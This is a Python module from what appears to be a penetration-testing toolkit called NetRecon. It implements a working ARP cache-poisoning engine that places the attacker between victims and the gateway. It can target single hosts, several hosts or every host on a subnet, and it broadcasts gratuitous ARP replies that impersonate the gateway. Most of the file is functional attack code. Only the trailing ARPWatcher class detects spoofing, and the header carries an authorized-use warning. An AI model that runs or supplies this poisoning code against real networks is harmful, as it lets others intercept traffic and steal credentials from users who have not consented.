"""
NetRecon — ARP Spoofer Module
Positions the attacker between victim(s) and gateway via continuous
ARP cache poisoning. Supports single-target, multi-target, and
subnet-wide poisoning with auto-restore on exit.

⚠️  Authorized testing only. ARP spoofing is illegal on unauthorized networks.
"""

from __future__ import annotations

import atexit
import ipaddress
import signal
import threading
import time
from typing import Callable, Optional

from netrecon.utils.console import console, print_info, print_success, print_warning


# ── helpers ───────────────────────────────────────────────────────────────────

def _resolve_mac(ip: str) -> Optional[str]:
    """Resolve an IP → MAC via ARP (kernel table then Scapy probe)."""
    import subprocess
    try:
        r = subprocess.run(["arp", "-n", ip], capture_output=True, text=True, timeout=3)
        for line in r.stdout.splitlines():
            parts = line.split()
            if len(parts) >= 3 and ":" in parts[2] and len(parts[2]) == 17:
                return parts[2].upper()
    except Exception:
        pass
    try:
        from scapy.all import ARP, Ether, srp
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        answered, _ = srp(pkt, timeout=2, verbose=False)
        if answered:
            return answered[0][1].hwsrc.upper()
    except Exception:
        pass
    return None


def _send_arp(pdst: str, hwdst: str, psrc: str, hwsrc: str = None,
              op: int = 2, count: int = 1) -> None:
    """Send ARP packet(s) using Scapy."""
    from scapy.all import ARP, send
    kwargs = dict(op=op, pdst=pdst, hwdst=hwdst, psrc=psrc)
    if hwsrc:
        kwargs["hwsrc"] = hwsrc
    send(ARP(**kwargs), verbose=False, count=count)


# ── ARPTarget dataclass ───────────────────────────────────────────────────────

class ARPTarget:
    """Holds resolved IPs/MACs for one victim↔gateway pair."""
    def __init__(self, victim_ip: str, gateway_ip: str):
        self.victim_ip   = victim_ip
        self.gateway_ip  = gateway_ip
        self.victim_mac  = _resolve_mac(victim_ip)
        self.gateway_mac = _resolve_mac(gateway_ip)

    def is_resolved(self) -> bool:
        return bool(self.victim_mac and self.gateway_mac)

    def __repr__(self):
        return f"<ARPTarget {self.victim_ip} → {self.gateway_ip}>"


# ── Main ARPSpoofer ───────────────────────────────────────────────────────────

class ARPSpoofer:
    """Continuous bidirectional ARP cache poisoning engine.

    Poisons both victim→gateway and gateway→victim entries so all traffic
    flows through the attacker machine (IP forwarding must be enabled
    separately via ``netfilter.enable_ip_forward()``).

    Usage::

        spoofer = ARPSpoofer("eth0", interval=2)
        spoofer.add_target("192.168.1.5", "192.168.1.1")
        spoofer.start()
        # ... do attack work ...
        spoofer.stop()   # sends corrective ARP packets, restores tables
    """

    def __init__(
        self,
        interface: str,
        interval:  float = 2.0,
        on_tick:   Optional[Callable[[int], None]] = None,
        max_arp_pps: int = 50,
        gratuitous: bool = False,
    ):
        """
        Args:
            interface: Network interface (e.g. ``"eth0"``).
            interval:  Seconds between ARP poison rounds (default 2.0).
            on_tick:   Optional callback called every round with poison count.
        """
        self.interface = interface
        self.interval  = interval
        self.on_tick   = on_tick
        self.max_arp_pps = max_arp_pps
        self.gratuitous = gratuitous

        self._targets:  list[ARPTarget] = []
        self._running   = False
        self._thread:   Optional[threading.Thread] = None
        self._packets_sent = 0
        self._rate_window_started = time.time()
        self._rate_window_packets = 0
        self._lock      = threading.Lock()

        atexit.register(self._cleanup)
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                signal.signal(sig, self._signal_handler)
            except (OSError, ValueError):
                pass

    # ── Target management ─────────────────────────────────────────────────────

    def add_target(self, victim_ip: str, gateway_ip: str) -> ARPTarget:
        """Resolve and register a victim/gateway pair.

        Args:
            victim_ip:   IP of the host to MITM.
            gateway_ip:  IP of the gateway/router.

        Returns:
            ``ARPTarget`` with resolved MACs (or raises if unresolvable).

        Raises:
            RuntimeError: If victim or gateway MAC cannot be resolved.
        """
        t = ARPTarget(victim_ip, gateway_ip)
        if not t.victim_mac:
            raise RuntimeError(
                f"Cannot resolve MAC for victim {victim_ip}. "
                "Is the host online and reachable?"
            )
        if not t.gateway_mac:
            raise RuntimeError(
                f"Cannot resolve MAC for gateway {gateway_ip}. "
                "Check your default route."
            )
        with self._lock:
            self._targets.append(t)
        return t

    def add_subnet(self, gateway_ip: str, subnet_cidr: str) -> list[ARPTarget]:
        """Poison every host in a subnet (use responsibly — affects the whole LAN).

        Args:
            gateway_ip:  IP of the gateway.
            subnet_cidr: CIDR notation, e.g. ``"192.168.1.0/24"``.

        Returns:
            List of successfully resolved ``ARPTarget`` objects.
        """
        net = ipaddress.IPv4Network(subnet_cidr, strict=False)
        resolved = []
        for host in net.hosts():
            ip = str(host)
            if ip == gateway_ip:
                continue
            try:
                t = self.add_target(ip, gateway_ip)
                resolved.append(t)
            except RuntimeError:
                pass   # host offline / unreachable
        return resolved

    def get_targets(self) -> list[ARPTarget]:
        with self._lock:
            return list(self._targets)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin background ARP poisoning loop."""
        if self._running:
            return
        self._running = True
        self._thread  = threading.Thread(target=self._loop, daemon=True,
                                          name="arp-spoofer")
        self._thread.start()

    def stop(self) -> None:
        """Stop poisoning and restore correct ARP tables."""
        self._running = False
        if self._thread:
            self._thread.join(timeout=max(self.interval * 2, 5))
        self._restore_all()

    @property
    def packets_sent(self) -> int:
        return self._packets_sent

    @property
    def effective_interval(self) -> float:
        return self.interval

    def is_running(self) -> bool:
        return self._running

    # ── Internal ──────────────────────────────────────────────────────────────

    def _loop(self) -> None:
        while self._running:
            with self._lock:
                targets = list(self._targets)
            for t in targets:
                try:
                    self._throttle_if_needed()
                    # Tell victim: "I am the gateway"
                    _send_arp(
                        pdst=t.victim_ip, hwdst=t.victim_mac,
                        psrc=t.gateway_ip
                    )
                    # Tell gateway: "I am the victim"
                    _send_arp(
                        pdst=t.gateway_ip, hwdst=t.gateway_mac,
                        psrc=t.victim_ip
                    )
                    self._packets_sent += 2
                    self._rate_window_packets += 2
                    if self.gratuitous:
                        self.send_gratuitous()
                except Exception:
                    pass
            if self.on_tick:
                try:
                    self.on_tick(self._packets_sent)
                except Exception:
                    pass
            time.sleep(self.interval)

    def _throttle_if_needed(self) -> None:
        """Slow poisoning rounds if the configured ARP packet rate is exceeded."""
        if self.max_arp_pps <= 0:
            return
        now = time.time()
        elapsed = now - self._rate_window_started
        if elapsed >= 1.0:
            rate = self._rate_window_packets / elapsed
            self._rate_window_started = now
            self._rate_window_packets = 0
            if rate > self.max_arp_pps:
                old_interval = self.interval
                self.interval = min(self.interval * 1.5, 10.0)
                if self.interval != old_interval:
                    print_warning(
                        f"ARP rate {rate:.1f}pps exceeded threshold "
                        f"{self.max_arp_pps}pps; throttling interval to {self.interval:.2f}s"
                    )

    def _restore_all(self) -> None:
        """Send corrective ARP replies to all targets (×4 for reliability)."""
        with self._lock:
            targets = list(self._targets)
        for t in targets:
            try:
                # Correct victim's table
                _send_arp(
                    pdst=t.victim_ip, hwdst=t.victim_mac,
                    psrc=t.gateway_ip, hwsrc=t.gateway_mac,
                    count=4,
                )
                # Correct gateway's table
                _send_arp(
                    pdst=t.gateway_ip, hwdst=t.gateway_mac,
                    psrc=t.victim_ip, hwsrc=t.victim_mac,
                    count=4,
                )
            except Exception:
                pass

    def _cleanup(self) -> None:
        if self._running:
            self._running = False
            self._restore_all()

    def _signal_handler(self, signum, frame) -> None:
        self._cleanup()
        raise SystemExit(0)

    def send_gratuitous(self) -> None:
        """Send gratuitous ARP announcements for all active targets.

        Gratuitous ARP is an unsolicited ARP reply sent to the broadcast
        address. It updates ALL hosts' caches simultaneously without waiting
        for individual ARP requests — more effective than targeted spoofing
        on switches with aggressive ARP learning.

        Sends one gratuitous ARP per target pair (impersonating gateway).
        """
        from scapy.all import ARP, Ether, sendp
        with self._lock:
            targets = list(self._targets)
        for t in targets:
            try:
                # Announce: "I am the gateway" to everyone
                pkt = (
                    Ether(dst="ff:ff:ff:ff:ff:ff")
                    / ARP(
                        op=2,
                        psrc=t.gateway_ip,
                        hwsrc=self._get_own_mac(),
                        pdst=t.gateway_ip,
                        hwdst="ff:ff:ff:ff:ff:ff",
                    )
                )
                sendp(pkt, iface=self.interface, verbose=False)
                self._packets_sent += 1
                self._rate_window_packets += 1
            except Exception:
                pass

    @staticmethod
    def _get_own_mac() -> str:
        """Return the current MAC of this machine's primary interface."""
        try:
            from scapy.all import get_if_hwaddr, conf
            return get_if_hwaddr(conf.iface)
        except Exception:
            return "00:00:00:00:00:00"


# ─────────────────────────────────────────────────────────────────────────────
# Gratuitous ARP Helper
# ─────────────────────────────────────────────────────────────────────────────

def send_gratuitous_arp(ip: str, mac: str, interface: str, count: int = 3) -> None:
    """Send ``count`` gratuitous ARP packets for ``ip`` claiming it's ``mac``.

    Useful for:
      • Quickly updating an entire subnet's ARP cache.
      • Announcing a new IP after MAC spoofing.
      • Testing ARP poisoning detection tools.

    Args:
        ip:        The IP address to announce (becomes the ARP sender IP).
        mac:       The MAC address to advertise (usually our spoofed MAC).
        interface: Network interface to send from.
        count:     Number of packets to send (default 3).

    Example::

        send_gratuitous_arp("192.168.1.1", "aa:bb:cc:dd:ee:ff", "eth0")
    """
    from scapy.all import ARP, Ether, sendp
    pkt = (
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
        / ARP(op=2, psrc=ip, hwsrc=mac, pdst=ip, hwdst="ff:ff:ff:ff:ff:ff")
    )
    sendp(pkt, iface=interface, verbose=False, count=count)


# ─────────────────────────────────────────────────────────────────────────────
# ARP Watcher (detect counter-spoofing / ARP changes)
# ─────────────────────────────────────────────────────────────────────────────

class ARPWatcher:
    """Monitor ARP traffic to detect ARP spoofing and counter-spoofing.

    Builds a baseline of IP → MAC mappings from observed ARP packets.
    When a known IP starts advertising with a DIFFERENT MAC, it fires
    an alert (either someone is ARP-spoofing, or a device changed its MAC).

    Also implements ARP storm detection: if more than ``storm_threshold``
    ARP packets arrive per second, the rate-limiter fires an alert.

    Usage::

        watcher = ARPWatcher(
            interface="eth0",
            on_change=lambda e: print(f"ARP change: {e}"),
            on_storm=lambda rate: print(f"ARP storm: {rate} pps"),
        )
        watcher.start()
        time.sleep(120)
        watcher.stop()
        print(watcher.get_baseline())
        print(watcher.get_alerts())

    Args:
        interface:       Network interface to monitor.
        storm_threshold: ARP packets/sec that triggers storm alert.
        on_change:       Callback for MAC change events.
        on_storm:        Callback when ARP rate exceeds threshold.
    """

    def __init__(
        self,
        interface:       str = "eth0",
        storm_threshold: int = 50,
        on_change:       Optional[Callable[[dict], None]] = None,
        on_storm:        Optional[Callable[[int], None]] = None,
    ):
        self.interface       = interface
        self.storm_threshold = storm_threshold
        self.on_change       = on_change
        self.on_storm        = on_storm

        self._lock     = threading.Lock()
        self._baseline: dict[str, str] = {}      # ip → mac
        self._alerts:   list[dict]     = []
        self._sniffer  = None
        self._running  = False

        # Storm detection counters
        self._pkt_count      = 0
        self._last_storm_check = time.time()
        self._storm_alerted  = False

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin monitoring ARP traffic."""
        from scapy.all import AsyncSniffer
        self._running = True
        self._sniffer = AsyncSniffer(
            iface=self.interface,
            filter="arp",
            prn=self._handle,
            store=False,
        )
        self._sniffer.start()

    def stop(self) -> None:
        self._running = False
        if self._sniffer and self._sniffer.running:
            try:
                self._sniffer.stop()
            except Exception:
                pass

    def is_running(self) -> bool:
        return bool(self._sniffer and self._sniffer.running)

    # ── Query ─────────────────────────────────────────────────────────────────

    def get_baseline(self) -> dict:
        """Return the current IP→MAC baseline."""
        with self._lock:
            return dict(self._baseline)

    def get_alerts(self) -> list[dict]:
        """Return all detected ARP change alerts."""
        return list(self._alerts)

    def alert_count(self) -> int:
        return len(self._alerts)

    # ── Handler ───────────────────────────────────────────────────────────────

    def _handle(self, pkt) -> None:
        try:
            from scapy.all import ARP
            if not pkt.haslayer(ARP):
                return

            arp = pkt[ARP]
            src_ip  = arp.psrc
            src_mac = arp.hwsrc.upper()

            if not src_ip or src_ip == "0.0.0.0":
                return

            # Storm detection
            self._pkt_count += 1
            now = time.time()
            elapsed = now - self._last_storm_check
            if elapsed >= 1.0:
                rate = int(self._pkt_count / elapsed)
                self._pkt_count = 0
                self._last_storm_check = now
                if rate >= self.storm_threshold:
                    if not self._storm_alerted:
                        self._storm_alerted = True
                        if self.on_storm:
                            try:
                                self.on_storm(rate)
                            except Exception:
                                pass
                else:
                    self._storm_alerted = False

            # Baseline tracking
            with self._lock:
                existing_mac = self._baseline.get(src_ip)
                if existing_mac is None:
                    self._baseline[src_ip] = src_mac
                elif existing_mac != src_mac:
                    # MAC change detected!
                    alert = {
                        "timestamp":  time.strftime("%H:%M:%S"),
                        "ip":         src_ip,
                        "old_mac":    existing_mac,
                        "new_mac":    src_mac,
                        "type":       "ARP_MAC_CHANGE",
                        "suspicious": True,
                    }
                    self._alerts.append(alert)
                    self._baseline[src_ip] = src_mac   # update baseline
                    if self.on_change:
                        try:
                            self.on_change(alert)
                        except Exception:
                            pass
        except Exception:
            pass
